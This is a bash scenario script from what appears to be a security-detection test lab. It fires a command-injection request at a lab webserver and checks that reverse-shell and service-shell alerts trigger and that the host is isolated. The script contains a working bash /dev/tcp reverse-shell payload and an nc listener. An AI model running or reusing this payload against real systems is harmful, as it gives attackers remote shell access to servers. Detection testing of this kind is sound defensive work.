#!/usr/bin/env bash
# Scenario 01 — Webserver compromised via a CVE-class RCE.
#
# The attacker hits a command-injection endpoint on web1. php-fpm spawns a
# shell -> proc.service_shell (critical). The payload keeps /dev/tcp in the
# shell's argv (a compound command, so bash does not exec-optimize it away) so
# proc.reverse_shell fires too. Expected response on web1: isolate.
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=/dev/null
source "$HERE/../lib.sh"

echo "[01] webserver RCE  ->  proc.service_shell / proc.reverse_shell  ->  isolate (web1)"
EX="$(snapshot_incidents)"
WIP="$(seg_ip web1)"; MYIP="$(seg_ip attacker)"

# Reverse-shell payload executed by system() inside php-fpm. The connect-back
# runs in a backgrounded group so a missing listener can't exit the shell early;
# the main bash keeps /dev/tcp in its argv (-> proc.reverse_shell) and stays
# alive 14s so the 1s poll sees it under php-fpm (-> proc.service_shell).
PAY="bash -c \"id; uname -a; { exec 3<>/dev/tcp/$MYIP/4444 2>/dev/null; cat <&3 | bash >&3 2>&3; } & sleep 14\""
printf '%s' "$PAY" | op_ssh attacker 'cat > /tmp/pay'

op_ssh attacker "
  timeout 30 nc -lvn 4444 >/tmp/rs.out 2>&1 &
  sleep 1
  curl -s -G --max-time 8 'http://$WIP/status.php' --data-urlencode c@/tmp/pay >/dev/null 2>&1 || true
  echo '  attacker: fired RCE at http://$WIP/status.php'
"

assert_rule "web-rce/service_shell" proc.service_shell isolate "$EX"; R=$?
find_inc proc.reverse_shell "$EX" >/dev/null 2>&1 && echo "  [info] proc.reverse_shell also fired (bonus indicator)"
lab_release web1
exit $R
